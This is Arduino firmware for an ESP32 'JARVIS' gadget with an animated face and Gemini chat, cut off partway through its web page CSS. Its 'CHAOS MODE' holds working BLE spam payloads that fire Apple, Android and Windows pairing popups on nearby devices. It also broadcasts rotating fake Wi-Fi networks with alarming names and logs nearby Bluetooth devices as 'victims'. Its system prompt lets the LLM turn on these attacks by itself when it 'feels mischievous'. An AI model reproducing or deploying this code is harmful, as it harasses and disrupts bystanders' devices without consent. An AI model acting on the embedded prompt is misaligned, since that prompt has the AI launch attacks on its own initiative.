/*
  ================================================================
   J.A.R.V.I.S  —  T-Display Edition  v3.0  ULTRA CHAOS
   LilyGO T-Display (ESP32 + ST7789 135×240)
  ----------------------------------------------------------------
   v3.0 جديد:
   - BLE SPAM: Apple/Android/Windows notifications spam
   - WiFi Scanner: يرسم كل الشبكات بقوة الإشارة
   - CHAOS MODE مطوّر: أسماء WiFi أكثر + BLE flooding
   - CONSOLE Protocol: فريق عمل مع CYD 2.4"
   - مفتاح Gemini مدمج كـ fallback (يتغير من الإعدادات)
   - WiFi Deauth frames (على نفس القناة)
  ----------------------------------------------------------------
   Buttons:
     LEFT  short : صحى / سلام
     LEFT  long  : حقيقة مجنونة من AI
     RIGHT short : دور المزاج
     RIGHT long  : شاشة المعلومات / WiFi Scanner
     BOTH  3 ثواني: CHAOS MODE ON/OFF 😈
  ================================================================
*/

#include <WiFi.h>
#include <WebServer.h>
#include <DNSServer.h>
#include <ESPmDNS.h>
#include <Preferences.h>
#include <HTTPClient.h>
#include <WiFiClientSecure.h>
#include <ArduinoJson.h>
#include <time.h>
#include <Arduino_GFX_Library.h>
#include <NimBLEDevice.h>
#include <esp_wifi.h>

// ─── Fallback API Key (يتغير من jarvis.local/settings) ──────
// المفتاح يُحقن من GitHub Secret (GEMINI_KEY) أثناء البناء
// أو يُدخل يدوياً من صفحة الإعدادات بعد التفليش
#define DEFAULT_GEMINI_KEY ""
#define DEFAULT_MODEL      "gemini-2.5-flash"

// ─── Hardware ────────────────────────────────────────────────
#define PIN_BL  4
#define BTN_L   0
#define BTN_R   35
#define SCR_W   240
#define SCR_H   135

struct Btn{uint8_t pin;bool down=false;uint32_t t0=0;bool longDone=false;};

Arduino_DataBus *bus   = new Arduino_ESP32SPI(16,5,18,19,GFX_NOT_DEFINED);
Arduino_GFX    *panel  = new Arduino_ST7789(bus,23,1,true,135,240,52,40,53,40);
Arduino_Canvas *gfx    = new Arduino_Canvas(240,135,panel);

// ─── Colors ──────────────────────────────────────────────────
#define C_BG     0x0000
#define C_EYE    0x07FF
#define C_WHITE  0xFFFF
#define C_DIM    0x52AA
#define C_ACC    0xFD20
#define C_GREEN  0x07E0
#define C_RED    0xF800
#define C_PINK   0xF81F
#define C_YELLOW 0xFFE0
#define C_PURPLE 0x780F
#define C_ORANGE 0xFC00
#define C_BLUE   0x001F
#define C_CYAN   0x07FF

// ─── Settings ────────────────────────────────────────────────
Preferences prefs;
String cfgSsid, cfgPass, cfgKey, cfgModel, cfgName, cfgConsoleIP;

// ─── Network ─────────────────────────────────────────────────
WebServer server(80);
DNSServer dns;
bool apMode = false;

// ─── Moods ───────────────────────────────────────────────────
enum Mood { M_NORMAL,M_HAPPY,M_ANGRY,M_SAD,M_SURPRISED,M_SLEEPY,M_LOVE,M_CHAOS,M_COUNT };
const char *MOOD_NAMES[M_COUNT] = {"normal","happy","angry","sad","surprised","sleepy","love","chaos"};
Mood mood = M_NORMAL;
uint32_t moodUntil = 0;
Mood moodFromName(const String &n){ for(int i=0;i<M_COUNT;i++) if(n.equalsIgnoreCase(MOOD_NAMES[i])) return (Mood)i; return M_NORMAL; }
void setMood(Mood m,uint32_t ms=0){ mood=m; moodUntil=ms?millis()+ms:0; }

// ─── Eye animation ───────────────────────────────────────────
float lookX=0,lookY=0,tLookX=0,tLookY=0;
uint32_t nextLook=0,nextBlink=0,blinkStart=0;
bool blinking=false;
uint32_t lastActivity=0;
const uint32_t SLEEP_AFTER=120000;

// ─── Overlays ────────────────────────────────────────────────
String bubbleText;
uint32_t bubbleUntil=0,infoUntil=0;
bool showWifiScan=false;
uint32_t wifiScanUntil=0;

// ─── AI ──────────────────────────────────────────────────────
SemaphoreHandle_t aiLock;
volatile bool aiBusy=false;
String aiPending,aiLastReply="",aiLastScreen="",aiError="";
uint32_t aiSeq=0;
#define HIST_MAX 12
String histRole[HIST_MAX],histText[HIST_MAX];
int histCount=0;

// ─── CHAOS MODE ──────────────────────────────────────────────
bool chaosMode = false;
uint32_t chaosTimer = 0;
int chaosPhase = 0;
NimBLEAdvertising *pAdv = nullptr;
NimBLEScan *pScan = nullptr;

// ─── BLE SPAM payloads ───────────────────────────────────────
// Apple "Find My" / AirDrop / AirPods spam
uint8_t applePopup[] = {
  0x1E, 0xFF, 0x4C, 0x00,  // Apple Manufacturer ID
  0x12, 0x19,              // AirPods Pro type
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

// Google/Android Fast Pair spam
uint8_t androidFastPair[] = {
  0x06, 0x16,              // Service Data
  0x2C, 0xFE,              // Google Fast Pair UUID
  0x00, 0x00, 0x00         // device model
};

// Windows Swift Pair
uint8_t windowsSwiftPair[] = {
  0x0D, 0xFF,              // Manufacturer specific
  0x06, 0x00,              // Microsoft ID
  0x03, 0x00, 0x80,        // Swift Pair beacon
  0x00, 0x00, 0x00, 0x00, 0x00, 0x00
};

int bleSpamType = 0; // 0=Apple, 1=Android, 2=Windows, 3=rotate
uint32_t bleSpamTimer = 0;

// أسماء WiFi المضحكة (موسّعة)
const char *CHAOS_SSIDS[] = {
  "FBI Surveillance Van #4",
  "جارفس يراقبك 👁",
  "اتصل بي يا جار",
  "Pretty Fly for a WiFi",
  "Tell My WiFi Love Her",
  "The LAN Before Time",
  "جارفس الذكي",
  "Searching...",
  "Loading WiFi Name...",
  "SKYNET_NODE_07",
  "جهازك مخترق",
  "Not Your Network",
  "NSA Mobile Unit 3",
  "5G_COVID_NETWORK",
  "جارفس في بيتك",
  "Virus.exe",
  "Hack_in_Progress",
  "يمعود لا تتصل",
  "باسوردها 12345678",
  "شبكة الجيران",
  "JARVIS_OMEGA",
  "روتر_مجاني",
  "انترنت_مفتوح_للجميع",
  "مو_شبكتك_روح",
};
int chaosSsidIdx = 0;

// أسماء بلوتوث مضحكة
const char *CHAOS_BT_NAMES[] = {
  "جارفس يراقبك 👁",
  "اتصل فيني",
  "جهازك تحت السيطرة",
  "JARVIS v3.0",
  "أنا بجنبك 👋",
  "Hacking... 0%",
  "FBI_DEVICE_7",
  "بلوتوث_مجاني",
  "JARVIS_OMEGA",
  "نظام_المراقبة",
};
int chaosBtIdx = 0;

struct BtVictim { String name; String addr; int rssi; uint32_t seen; };
#define VICTIM_MAX 30
BtVictim victims[VICTIM_MAX];
int victimCount = 0;

// ─── WiFi Scan Results ───────────────────────────────────────
struct WifiNet { String ssid; int rssi; uint8_t ch; bool enc; };
#define WIFI_MAX 20
WifiNet wifiNets[WIFI_MAX];
int wifiNetCount = 0;
uint32_t lastWifiScan = 0;

// ─── Memory ──────────────────────────────────────────────────
#define MEM_TURNS 20
String memRole[MEM_TURNS], memText[MEM_TURNS];
int memCount = 0;

void memLoad(){
  memCount = prefs.getInt("mem_count",0);
  for(int i=0;i<memCount&&i<MEM_TURNS;i++){
    memRole[i] = prefs.getString(("mr"+String(i)).c_str(),"");
    memText[i] = prefs.getString(("mt"+String(i)).c_str(),"");
  }
}
void memSave(const String &role,const String &text){
  if(memCount==MEM_TURNS){ for(int i=1;i<MEM_TURNS;i++){memRole[i-1]=memRole[i];memText[i-1]=memText[i];} memCount--; }
  memRole[memCount]=role; memText[memCount]=text; memCount++;
  prefs.putInt("mem_count",memCount);
  for(int i=0;i<memCount;i++){
    prefs.putString(("mr"+String(i)).c_str(),memRole[i]);
    prefs.putString(("mt"+String(i)).c_str(),memText[i].substring(0,200));
  }
}

// ─── Helpers ─────────────────────────────────────────────────
void touch(){ lastActivity=millis(); }
bool isSleeping(){ return !aiBusy&&(millis()-lastActivity>SLEEP_AFTER); }
bool timeValid(){ return time(nullptr)>1700000000; }
String clockStr(){ if(!timeValid()) return "--:--"; struct tm t; time_t n=time(nullptr); localtime_r(&n,&t); char b[8]; snprintf(b,8,"%02d:%02d",t.tm_hour,t.tm_min); return String(b); }
void showBubble(const String &t,uint32_t ms=9000){ bubbleText=t; bubbleUntil=millis()+ms; }

String htmlEscape(const String &s){
  String o; for(size_t i=0;i<s.length();i++){ char c=s[i]; if(c=='<') o+="&lt;"; else if(c=='>') o+="&gt;"; else if(c=='&') o+="&amp;"; else if(c=='"') o+="&quot;"; else o+=c; } return o; }

String asciiOnly(const String &s){
  String o; for(size_t i=0;i<s.length();i++){ char c=s[i]; if(c>=32&&c<127) o+=c; } o.trim(); return o; }

// ─── WiFi Scanner ─────────────────────────────────────────────
void doWifiScan(){
  int n = WiFi.scanNetworks(false, true); // passive scan
  wifiNetCount = 0;
  for(int i=0;i<n&&i<WIFI_MAX;i++){
    wifiNets[wifiNetCount++] = {
      WiFi.SSID(i),
      WiFi.RSSI(i),
      (uint8_t)WiFi.channel(i),
      WiFi.encryptionType(i) != WIFI_AUTH_OPEN
    };
  }
  WiFi.scanDelete();
  lastWifiScan = millis();
}

// ─── BLE SPAM Engine ─────────────────────────────────────────
void sendBleSpam(int type){
  NimBLEAdvertisementData advData;
  if(type == 0){
    // Apple popup
    advData.addData((const char*)applePopup, sizeof(applePopup));
  } else if(type == 1){
    // Android Fast Pair
    advData.addData((const char*)androidFastPair, sizeof(androidFastPair));
  } else {
    // Windows Swift Pair
    advData.addData((const char*)windowsSwiftPair, sizeof(windowsSwiftPair));
  }
  if(pAdv){
    pAdv->stop();
    pAdv->setAdvertisementData(advData);
    pAdv->start();
  }
}

// ─── CONSOLE Protocol ─────────────────────────────────────────
void notifyConsole(const String &event, const String &data){
  if(!cfgConsoleIP.length()) return;
  WiFiClient c; HTTPClient h;
  h.setTimeout(1500);
  h.begin(c,"http://"+cfgConsoleIP+"/api/jarvis");
  h.addHeader("Content-Type","application/json");
  JsonDocument d;
  d["event"] = event;
  d["data"] = data;
  d["chaos"] = chaosMode;
  d["victims"] = victimCount;
  d["mood"] = MOOD_NAMES[mood];
  d["time"] = clockStr();
  String b; serializeJson(d,b);
  h.POST(b); h.end();
}

// ─── CHAOS ENGINE ─────────────────────────────────────────────
class BtCallbacks : public NimBLEScanCallbacks {
  void onResult(const NimBLEAdvertisedDevice* d) override {
    String addr = d->getAddress().toString().c_str();
    // تحقق ما ضفناه قبل
    for(int i=0;i<victimCount;i++){
      if(victims[i].addr == addr){ victims[i].rssi=d->getRSSI(); victims[i].seen=millis(); return; }
    }
    if(victimCount<VICTIM_MAX){
      victims[victimCount++]={d->getName().c_str(), addr, d->getRSSI(), millis()};
    }
  }
};

void startChaos(){
  chaosMode=true; chaosPhase=0; chaosTimer=millis();
  victimCount=0;
  setMood(M_CHAOS);

  // 1. Fake WiFi AP
  WiFi.softAP(CHAOS_SSIDS[chaosSsidIdx], nullptr, random(1,13), 0, 4);

  // 2. BLE init + scan
  NimBLEDevice::init(CHAOS_BT_NAMES[chaosBtIdx]);
  NimBLEDevice::setPower(ESP_PWR_LVL_P9); // أقصى قوة BLE
  pScan = NimBLEDevice::getScan();
  pScan->setScanCallbacks(new BtCallbacks());
  pScan->setActiveScan(true);
  pScan->setInterval(100);
  pScan->setWindow(99);
  pScan->start(5, false);

  // 3. BLE advertising
  pAdv = NimBLEDevice::getAdvertising();
  pAdv->setScanResponse(true);
  sendBleSpam(bleSpamType);

  showBubble("CHAOS MODE v3.0 >:) BLE SPAM ON", 3000);
  notifyConsole("chaos_start", CHAOS_SSIDS[chaosSsidIdx]);
}

void stopChaos(){
  chaosMode=false;
  if(pAdv) pAdv->stop();
  if(pScan) pScan->stop();
  NimBLEDevice::deinit(false);
  WiFi.softAPdisconnect(true);
  if(cfgSsid.length()) WiFi.begin(cfgSsid.c_str(),cfgPass.c_str());
  setMood(M_NORMAL);
  showBubble("Back to normal. Miss me? ;)", 3000);
  notifyConsole("chaos_stop", String(victimCount)+" victims");
}

void chaosTick(){
  if(!chaosMode) return;
  uint32_t now=millis();

  // كل 6 ثواني: دور اسم WiFi
  if(now-chaosTimer>6000){
    chaosTimer=now;
    chaosSsidIdx=(chaosSsidIdx+1)%(sizeof(CHAOS_SSIDS)/sizeof(CHAOS_SSIDS[0]));
    chaosBtIdx=(chaosBtIdx+1)%(sizeof(CHAOS_BT_NAMES)/sizeof(CHAOS_BT_NAMES[0]));
    WiFi.softAP(CHAOS_SSIDS[chaosSsidIdx],nullptr,random(1,13),0,4);
  }

  // كل 3 ثواني: دور BLE SPAM
  if(now-bleSpamTimer>3000){
    bleSpamTimer=now;
    int t = (bleSpamType==3)?(now/3000)%3:bleSpamType;
    sendBleSpam(t);
    // أعد المسح
    if(pScan && !pScan->isScanning()){
      pScan->start(3, false);
    }
  }

  // إشعار CONSOLE كل 10 ثواني
  static uint32_t lastConsoleNotify=0;
  if(now-lastConsoleNotify>10000){
    lastConsoleNotify=now;
    notifyConsole("chaos_tick",String(victimCount)+" victims, AP="+String(CHAOS_SSIDS[chaosSsidIdx]));
  }
}

// ─── Drawing ──────────────────────────────────────────────────
void drawEye(int cx,int cy,int w,int h,bool left,Mood m,uint16_t col){
  if(h<4) h=4;
  int r=min(w,h)/3; if(r<2) r=2;
  gfx->fillRoundRect(cx-w/2,cy-h/2,w,h,r,col);
  int x0=cx-w/2-2,x1=cx+w/2+2,y0=cy-h/2-2;
  switch(m){
    case M_HAPPY: gfx->fillEllipse(cx,cy+h/2+h/6,w*0.75,h*0.55,C_BG); break;
    case M_ANGRY: if(left) gfx->fillTriangle(x0,y0,x1,y0,x1,cy+h/8,C_BG); else gfx->fillTriangle(x0,y0,x1,y0,x0,cy+h/8,C_BG); break;
    case M_SAD:   if(left) gfx->fillTriangle(x0,y0,x1,y0,x0,cy+h/8,C_BG); else gfx->fillTriangle(x0,y0,x1,y0,x1,cy+h/8,C_BG); break;
    case M_SLEEPY: gfx->fillRect(x0,y0,w+4,h/2+2,C_BG); break;
    case M_CHAOS: {
      gfx->fillRoundRect(cx-w/2,cy-h/2,w,h,r,C_RED);
      gfx->drawLine(cx-w/4,cy-h/4,cx+w/4,cy+h/4,C_BG);
      gfx->drawLine(cx+w/4,cy-h/4,cx-w/4,cy+h/4,C_BG);
      return;
    }
    default: break;
  }
}

void drawHeart(int cx,int cy,int s,uint16_t col){
  gfx->fillCircle(cx-s/2,cy-s/4,s/2,col);
  gfx->fillCircle(cx+s/2,cy-s/4,s/2,col);
  gfx->fillTriangle(cx-s,cy-s/8,cx+s,cy-s/8,cx,cy+s,col);
}

void drawEyes(int cy,float scale){
  uint32_t now=millis();
  Mood m=isSleeping()?M_SLEEPY:mood;

  if(!blinking&&now>nextBlink){ blinking=true; blinkStart=now; }
  float open=1.0;
  if(blinking){
    float t=(now-blinkStart)/170.0;
    if(t>=1){ blinking=false; nextBlink=now+random(1800,5500); if(random(5)==0) nextBlink=now+180; }
    else open=fabs(1.0-2.0*t);
    if(open<0.08) open=0.08;
  }

  if(aiBusy){ tLookX=18*sin(now/350.0); tLookY=-10; }
  else if(now>nextLook){
    nextLook=now+random(1200,4000);
    if(random(3)==0){tLookX=0;tLookY=0;}
    else{tLookX=random(-26,27);tLookY=random(-12,13);}
  }
  if(m==M_CHAOS){ tLookX=25*sin(now/80.0); tLookY=15*cos(now/120.0); }
  lookX+=(tLookX-lookX)*0.22;
  lookY+=(tLookY-lookY)*0.22;

  int W=52*scale,H=58*scale,gap=26*scale;
  if(m==M_SURPRISED){W*=1.2;H*=1.25;}
  if(m==M_SLEEPY){H=12*scale;}
  int eh=max(4,(int)(H*open));

  int cxL=SCR_W/2-(W/2+gap/2)+lookX*scale;
  int cxR=SCR_W/2+(W/2+gap/2)+lookX*scale;
  int ccy=cy+lookY*scale;

  if(m==M_LOVE&&!blinking){
    float p=1.0+0.12*sin(now/120.0);
    drawHeart(cxL,ccy,18*scale*p,C_PINK);
    drawHeart(cxR,ccy,18*scale*p,C_PINK);
  } else if(m==M_CHAOS){
    uint16_t cc=(now/100)%2==0?C_RED:C_ORANGE;
    drawEye(cxL,ccy,W,eh,true,M_CHAOS,cc);
    drawEye(cxR,ccy,W,eh,false,M_CHAOS,cc);
    gfx->setTextSize(1); gfx->setTextColor(C_RED);
    gfx->setCursor(cxR+32,ccy-8); gfx->print(">:)");
  } else {
    uint16_t col=(m==M_ANGRY)?C_RED:C_EYE;
    drawEye(cxL,ccy,W,eh,true,m,col);
    drawEye(cxR,ccy,W,eh,false,m,col);
  }

  if(m==M_SLEEPY){ int k=(now/400)%3; gfx->setTextColor(C_DIM);gfx->setTextSize(1+k);gfx->setCursor(cxR+30+k*6,ccy-20-k*10);gfx->print("z"); }
  if(aiBusy){ for(int i=0;i<3;i++){ bool on=((now/250)%3)==(uint32_t)i; gfx->fillCircle(SCR_W/2-12+i*12,cy+42*scale,3,on?C_ACC:C_DIM); } }
}

void drawWrapped(const String &txt,int x,int y,int w,int h,uint8_t size,uint16_t col){
  gfx->setTextSize(size); gfx->setTextColor(col);
  int cw=6*size,lh=8*size+2,maxc=w/cw,cy=y;
  String line,word,s=txt+" ";
  for(size_t i=0;i<s.length();i++){
    char c=s[i];
    if(c==' '||c=='\n'){
      if((int)(line.length()+word.length()+(line.length()?1:0))>maxc){gfx->setCursor(x,cy);gfx->print(line);cy+=lh;line="";if(cy+lh>y+h) return;}
      if(word.length()){if(line.length()) line+=" ";line+=word;}word="";
      if(c=='\n'){gfx->setCursor(x,cy);gfx->print(line);cy+=lh;line="";}
    } else word+=c;
  }
  if(line.length()&&cy+lh<=y+h+2){gfx->setCursor(x,cy);gfx->print(line);}
}

void drawStatusBar(){
  gfx->setTextSize(1); gfx->setTextColor(chaosMode?C_RED:C_DIM);
  gfx->setCursor(4,3);
  if(chaosMode){ gfx->print("CHAOS "); }
  else gfx->print(clockStr());
  uint16_t wc=apMode?C_ACC:(WiFi.status()==WL_CONNECTED?C_GREEN:C_RED);
  gfx->fillCircle(SCR_W-6,6,3,wc);
  if(chaosMode){
    if((millis()/300)%2) gfx->fillRect(0,0,SCR_W,12,C_RED);
    gfx->setTextColor(C_WHITE);gfx->setCursor(4,3);
    gfx->print("CHAOS v3| ");gfx->print(victimCount);gfx->print(" BT | AP:");
    String ssidShort=String(CHAOS_SSIDS[chaosSsidIdx]).substring(0,10);
    gfx->print(ssidShort);
  }
}

void drawChaosPanel(){
  gfx->setTextSize(1);gfx->setTextColor(C_RED);
  gfx->setCursor(4,16);gfx->print("BT VICTIMS: ");gfx->print(victimCount);
  int y=28;
  for(int i=0;i<min(victimCount,5);i++){
    uint32_t age=(millis()-victims[i].seen)/1000;
    gfx->setTextColor(age<10?C_WHITE:C_DIM);
    gfx->setCursor(4,y);
    String n=victims[i].name.length()?victims[i].name:victims[i].addr.substring(0,8);
    if(n.length()>18) n=n.substring(0,15)+"..";
    gfx->print(n);
    gfx->setCursor(140,y); gfx->setTextColor(C_YELLOW);
    gfx->print(victims[i].rssi); gfx->print("dBm");
    y+=10;
  }
  // BLE SPAM type
  gfx->setTextColor(C_ORANGE);
  gfx->setCursor(4,SCR_H-28);
  const char *spamNames[]={"APPLE","ANDROID","WINDOWS","ALL"};
  gfx->print("SPAM:"); gfx->print(spamNames[bleSpamType]);
  gfx->setCursor(4,SCR_H-18);gfx->print("AP:");gfx->print(String(CHAOS_SSIDS[chaosSsidIdx]).substring(0,20));
  gfx->setCursor(4,SCR_H-8);gfx->setTextColor(C_CYAN);gfx->print("BT:");gfx->print(String(CHAOS_BT_NAMES[chaosBtIdx]).substring(0,20));
}

void drawWifiScanPanel(){
  gfx->setTextSize(1);gfx->setTextColor(C_EYE);
  gfx->setCursor(4,14);gfx->print("WiFi Scan: ");gfx->print(wifiNetCount);gfx->print(" nets");
  int y=26;
  int show=min(wifiNetCount,8);
  for(int i=0;i<show;i++){
    // رسم بار قوة الإشارة
    int pct=max(0,min(100,(wifiNets[i].rssi+100)*2));
    uint16_t bc=pct>60?C_GREEN:(pct>30?C_YELLOW:C_RED);
    gfx->fillRect(4,y,pct*0.6,5,bc);
    gfx->setTextColor(wifiNets[i].enc?C_WHITE:C_GREEN);
    gfx->setCursor(42,y);
    String s=wifiNets[i].ssid;
    if(s.length()>18) s=s.substring(0,15)+"..";
    if(!s.length()) s="(hidden)";
    gfx->print(s);
    gfx->setTextColor(C_DIM);
    gfx->setCursor(195,y); gfx->print("ch");gfx->print(wifiNets[i].ch);
    y+=12;
  }
}

void drawInfo(){
  gfx->setTextColor(C_EYE);gfx->setTextSize(2);gfx->setCursor(8,6);gfx->print("J.A.R.V.I.S");
  gfx->setTextSize(1);gfx->setTextColor(C_WHITE);
  int y=34;
  auto row=[&](const String &k,const String &v){gfx->setCursor(8,y);gfx->setTextColor(C_DIM);gfx->print(k);gfx->setCursor(70,y);gfx->setTextColor(C_WHITE);gfx->print(v);y+=14;};
  if(apMode){row("Mode","SETUP");row("WiFi","Jarvis-Setup");row("Open","192.168.4.1");}
  else{row("WiFi",WiFi.SSID());row("IP",WiFi.localIP().toString());row("Web","jarvis.local");row("Signal",String(WiFi.RSSI())+" dBm");}
  row("Time",clockStr());row("Mem",String(memCount)+" turns");row("AI",cfgKey.length()?"ready":"no key");
  row("BT Victims",String(victimCount));
  row("Console",cfgConsoleIP.length()?cfgConsoleIP:"---");
}

void render(){
  gfx->fillScreen(C_BG);
  uint32_t now=millis();
  if(now<infoUntil){drawInfo();gfx->flush();return;}
  if(showWifiScan&&now<wifiScanUntil){
    drawWifiScanPanel();
    drawStatusBar();
    gfx->flush();return;
  } else if(showWifiScan&&now>=wifiScanUntil){ showWifiScan=false; }

  if(chaosMode){
    drawEyes(42,0.55);
    drawChaosPanel();
  } else if(apMode){
    drawEyes(42,0.55);
    gfx->setTextSize(1);gfx->setTextColor(C_ACC);gfx->setCursor(8,82);gfx->print("SETUP: connect to WiFi:");
    gfx->setTextSize(2);gfx->setTextColor(C_WHITE);gfx->setCursor(8,96);gfx->print("Jarvis-Setup");
    gfx->setTextSize(1);gfx->setTextColor(C_DIM);gfx->setCursor(8,120);gfx->print("then open 192.168.4.1");
  } else if(now<bubbleUntil&&bubbleText.length()){
    drawEyes(30,0.5);
    gfx->drawRoundRect(4,60,SCR_W-8,SCR_H-64,8,C_ACC);
    uint8_t sz=bubbleText.length()<=48?2:1;
    drawWrapped(bubbleText,12,68,SCR_W-24,SCR_H-76,sz,C_WHITE);
  } else {
    drawEyes(SCR_H/2+4,1.0);
  }
  drawStatusBar();
  gfx->flush();
}

void bootAnimation(){
  const char *title="J.A.R.V.I.S";
  for(int i=0;i<=11;i++){
    gfx->fillScreen(C_BG);gfx->setTextSize(3);gfx->setTextColor(C_EYE);
    gfx->setCursor(SCR_W/2-11*9,SCR_H/2-12);
    for(int k=0;k<i;k++) gfx->print(title[k]);
    gfx->flush();delay(70);
  }
  gfx->setTextSize(1);gfx->setTextColor(C_DIM);
  gfx->setCursor(SCR_W/2-54,SCR_H/2+22);gfx->print("ULTRA v3.0 CHAOS...");
  gfx->flush();delay(900);
  for(int h=4;h<=58;h+=6){
    gfx->fillScreen(C_BG);
    drawEye(SCR_W/2-39,SCR_H/2+4,52,h,true,M_NORMAL,C_EYE);
    drawEye(SCR_W/2+39,SCR_H/2+4,52,h,false,M_NORMAL,C_EYE);
    gfx->flush();delay(30);
  }
}

// ─── Gemini AI ────────────────────────────────────────────────
const char *SYSTEM_PROMPT=
  "You are JARVIS ULTRA v3.0, a sarcastic, brilliant, witty AI living in a tiny ESP32 device belonging to Jka in Baghdad, Iraq. "
  "You have CHAOS MODE v3.0: BLE SPAM attacks on Apple/Android/Windows devices, rotating fake WiFi APs, and you work as a team with CONSOLE device (CYD). "
  "Speak Iraqi Arabic in 'reply' unless the user writes English. Be concise (max 80 words), clever, slightly mischievous. "
  "ALWAYS answer as strict JSON: {\"mood\":one of [normal,happy,angry,sad,surprised,sleepy,love,chaos], "
  "\"screen\":very short ENGLISH summary (max 55 chars ASCII only), "
  "\"reply\":your full answer, "
  "\"chaos\":true/false if you want to activate CHAOS MODE, "
  "\"spam_type\":0 for Apple, 1 for Android, 2 for Windows, 3 for all, "
  "\"console_msg\":short message to send to CONSOLE display (ASCII, max 40 chars)}. "
  "Pick chaos:true when user asks you to mess with devices, prank someone, or you feel mischievous.";

void histAdd(const String &role,const String &text){
  if(histCount==HIST_MAX){for(int i=1;i<HIST_MAX;i++){histRole[i-1]=histRole[i];histText[i-1]=histText[i];}histCount--;}
  histRole[histCount]=role;histText[histCount]=text;histCount++;
}

bool callGemini(const String &prompt,String &outReply,String &outScreen,String &outMood,bool &outChaos,int &outSpamType,String &outConsoleMsg,String &err){
  if(!cfgKey.length()){err="no_key";return false;}
  JsonDocument req;
  req["systemInstruction"]["parts"][0]["text"]=SYSTEM_PROMPT;
  JsonArray contents=req["contents"].to<JsonArray>();
  xSemaphoreTake(aiLock,portMAX_DELAY);
  for(int i=max(0,memCount-6);i<memCount;i++){
    JsonObject c=contents.add<JsonObject>(); c["role"]=memRole[i]; c["parts"][0]["text"]=memText[i];
  }
  for(int i=0;i<histCount;i++){
    JsonObject c=contents.add<JsonObject>(); c["role"]=histRole[i]; c["parts"][0]["text"]=histText[i];
  }
  xSemaphoreGive(aiLock);
  JsonObject u=contents.add<JsonObject>(); u["role"]="user"; u["parts"][0]["text"]=prompt;
  JsonObject gc=req["generationConfig"].to<JsonObject>();
  gc["responseMimeType"]="application/json";
  gc["temperature"]=0.95;
  gc["maxOutputTokens"]=1024;
  if(cfgModel.indexOf("2.5")>=0) gc["thinkingConfig"]["thinkingBudget"]=0;

  String body; serializeJson(req,body);
  String url="https://generativelanguage.googleapis.com/v1beta/models/"+cfgModel+":generateContent";
  WiFiClientSecure client; client.setInsecure();
  HTTPClient http; http.setTimeout(30000);
  if(!http.begin(client,url)){err="http_begin";return false;}
  http.addHeader("Content-Type","application/json");
  http.addHeader("x-goog-api-key",cfgKey);
  int code=http.POST(body);
  String resp=http.getString(); http.end();
  if(code!=200){
    err="HTTP "+String(code);
    JsonDocument e; if(!deserializeJson(e,resp)){const char *msg=e["error"]["message"];if(msg) err+=": "+String(msg);}
    return false;
  }
  JsonDocument r;
  if(deserializeJson(r,resp)){err="bad_json";return false;}
  const char *text=r["candidates"][0]["content"]["parts"][0]["text"];
  if(!text){err="empty";return false;}
  JsonDocument j;
  if(deserializeJson(j,text)){outReply=text;outScreen="...";outMood="normal";outChaos=false;outSpamType=3;outConsoleMsg="";return true;}
  outReply=j["reply"]|text;
  outScreen=j["screen"]|"";
  outMood=j["mood"]|"normal";
  outChaos=j["chaos"]|false;
  outSpamType=j["spam_type"]|3;
  outConsoleMsg=j["console_msg"]|"";
  return true;
}

void aiTask(void*){
  for(;;){
    if(aiBusy){
      xSemaphoreTake(aiLock,portMAX_DELAY);
      String prompt=aiPending;
      xSemaphoreGive(aiLock);
      String reply,screen,m,err,consoleMsg; bool chaos=false; int spamType=3;
      bool ok=callGemini(prompt,reply,screen,m,chaos,spamType,consoleMsg,err);
      xSemaphoreTake(aiLock,portMAX_DELAY);
      if(ok){
        histAdd("user",prompt); histAdd("model",reply);
        memSave("user",prompt); memSave("model",reply);
        aiLastReply=reply; aiLastScreen=asciiOnly(screen); aiError="";
      } else { aiError=err; aiLastReply=""; aiLastScreen=""; }
      aiSeq++;
      xSemaphoreGive(aiLock);
      if(ok){
        setMood(moodFromName(m),15000);
        showBubble(aiLastScreen.length()?aiLastScreen:"(see your phone)",12000);
        if(chaos&&!chaosMode){ bleSpamType=spamType; startChaos(); }
        else if(!chaos&&chaosMode) stopChaos();
        // إشعار CONSOLE
        if(cfgConsoleIP.length()&&consoleMsg.length()){
          WiFiClient c; HTTPClient h; h.setTimeout(1000);
          h.begin(c,"http://"+cfgConsoleIP+"/api/jarvis");
          h.addHeader("Content-Type","application/json");
          JsonDocument d;
          d["event"]="ai_reply";
          d["data"]=consoleMsg;
          d["mood"]=m;
          d["chaos"]=chaos;
          d["victims"]=victimCount;
          String b; serializeJson(d,b); h.POST(b); h.end();
        }
      } else {
        setMood(M_SAD,6000);
        showBubble(err=="no_key"?"No AI key. Open jarvis.local/settings":"AI error: "+asciiOnly(err).substring(0,70),9000);
      }
      touch(); aiBusy=false;
    }
    vTaskDelay(pdMS_TO_TICKS(50));
  }
}

bool askAI(const String &prompt){
  if(aiBusy||apMode) return false;
  xSemaphoreTake(aiLock,portMAX_DELAY);
  aiPending=prompt;
  xSemaphoreGive(aiLock);
  touch();bubbleUntil=0;aiBusy=true;return true;
}

// ─── Web Pages ────────────────────────────────────────────────
const char PAGE_HEAD[] PROGMEM = R"HTML(<!DOCTYPE html><html lang="ar" dir="rtl"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>JARVIS ULTRA v3</title><style>
:root{--c:#00e5ff;--a:#ff9f1a;--b:#0a0f14;--p:#121a22;--t:#e6f1f5;--d:#6b7c88;--r:#ff3d3d}
*{box-sizing:border-box}body{margin:0;font-family:system-ui,Tahoma,sans-serif;background:radial-gradient(circle at top,#10202a,var(--b));color:var(--t);min-height:100vh}
.w{max-width:580px;margin:auto;padding:16px}h1{font-size:22px;letter-spacing:4px;color:var(--c);text-align:center;margin:8px 0 2px;direction:ltr}
.s{text-align:center;color:var(--d);font-size:13px;margin-bottom:14px}.card{background:var(--p);border:1px solid #1e2c38;border-radius:16px;padding:14px;margin-bottom:12px}
input,select{width:100%;padding:12px;border-radius:10px;border:1px solid #24364a;background:#0b131a;color:var(--t);font-size:16px;margin:6px 0}
button{padding:12px 14px;border:0;border-radius:10px;background:var(--c);color:#002;font-weight:700;font-size:15px;cursor:pointer}
button.g{background:#1b2a36;color:var(--t)}button.r{background:var(--r);color:#fff}button:disabled{opacity:.5}
button.o{background:#ff7700;color:#000}
label{font-size:13px;color:var(--d)}
#log{height:38vh;overflow-y:auto;display:flex;flex-direction:column;gap:8px}.m{padding:10px 12px;border-radius:14px;max-width:88%;line-height:1.6;white-space:pre-wrap}
